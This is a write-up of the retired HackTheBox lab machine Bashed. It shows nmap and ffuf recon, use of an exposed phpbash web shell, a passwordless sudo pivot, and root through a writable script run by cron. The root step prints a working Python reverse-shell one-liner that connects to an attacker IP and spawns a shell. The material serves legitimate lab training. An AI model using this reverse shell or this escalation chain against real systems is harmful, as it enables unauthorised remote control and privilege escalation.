---
title: Bashed
date: 2026-11-30
description: An exposed phpbash web shell gives a www-data foothold, and a root cron on a scriptmanager-owned directory hands over root.
kind: machine
os: linux
difficulty: easy
retired: true
tags: [linux, web-shell, phpbash, sudo, cron, privilege-escalation]
map:
  - { node: "attacker", detail: "10.10.15.124", as: attacker }
  - { node: ":80 · Apache", detail: "/dev/phpbash.php → www-data", as: foothold, via: "GET /dev/" }
  - { node: "scriptmanager", detail: "owns /scripts/test.py", as: user, via: "sudo -u · NOPASSWD" }
  - { node: "root", detail: "cron runs test.py every minute", as: root, via: "cron" }
mapcaption: "The pivot is vertical — scriptmanager owns a file that root executes on a schedule."
---

Bashed is a Linux box that leaves a web shell sitting in a public directory. The author built phpbash on this exact server and left a copy at `/dev/phpbash.php`, which runs commands as `www-data` with no authentication. That is the user flag. Root comes from a cron job: a root-owned task runs any script dropped into a directory that a sudo-reachable account can write to.

Flags are redacted. HTB doesn't allow posting them.

## Recon

A full TCP scan finds a single open port:

```
sudo nmap -sS -Pn -p- -oA nmap 10.129.90.97
```

```
PORT   STATE SERVICE
80/tcp open  http
```

The site is a developer's blog. One post talks up a tool called phpbash and ends with a line that matters: the author says they built it on this exact server.

![The developer blog hints that phpbash was built here](devsite.png)

Content discovery turns up the directories that back that hint:

```
ffuf -u http://10.129.90.97/FUZZ -w common.txt -e .php
```

```
css        [Status: 301]
dev        [Status: 301]
fonts      [Status: 301]
images     [Status: 301]
js         [Status: 301]
php        [Status: 301]
uploads    [Status: 301]
```

## Foothold

`/dev` holds `phpbash.php`. phpbash is a standalone web shell: it draws a terminal in the browser and runs whatever you type as the web server user. There is no login. The session lands in `/home/arrexel` as `www-data`, so the user flag is a single `cat`:

```
www-data@bashed:/home/arrexel$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@bashed:/home/arrexel$ cat user.txt
<redacted>
```

The browser shell is awkward to work in and drops output, so the first real step is a Python reverse shell back to a listener, then a PTY upgrade:

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

## Privilege Escalation

`sudo -l` shows that `www-data` can run anything as the `scriptmanager` account, with no password:

```
User www-data may run the following commands on bashed:
    (scriptmanager : scriptmanager) NOPASSWD: ALL
```

So become that user directly:

```
sudo -u scriptmanager -i
```

## Root

`scriptmanager` owns `/scripts`, which holds two files:

```
scriptmanager@bashed:~$ ls -la /scripts
-rw-r--r-- 1 scriptmanager scriptmanager 58 Dec  4  2017 test.py
-rw-r--r-- 1 root          root          12 Nov 30 19:30 test.txt
```

`test.py` is owned by `scriptmanager`, but `test.txt` is owned by `root` and its timestamp updates on its own every minute. That pairing is the tell: something running as root executes `test.py` on a schedule and writes `test.txt` as output. `scriptmanager` can write `test.py`, so whatever goes in it runs as root.

Overwrite `test.py` with a reverse shell and wait on a second listener:

```
echo 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.15.124",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])' > /scripts/test.py
```

Within a minute the cron fires and the listener catches a root shell.

## Loot

```
root@bashed:/root# id
uid=0(root) gid=0(root) groups=0(root)
root@bashed:/root# cat /root/root.txt
<redacted>
```

## Notes

- The foothold is a left-behind development artifact. phpbash was the thing being demoed, and a copy stayed reachable at a guessable path with no auth. Content discovery found it in seconds.
- `NOPASSWD: ALL` for one service account to become another looks harmless until you see what the second account owns. Here it owned the directory a root cron trusted.
- The root step needs no exploit, just reading file ownership and timestamps. A root-owned file that updates on a schedule, next to a script a lower user can edit, is a cron running that script as root.
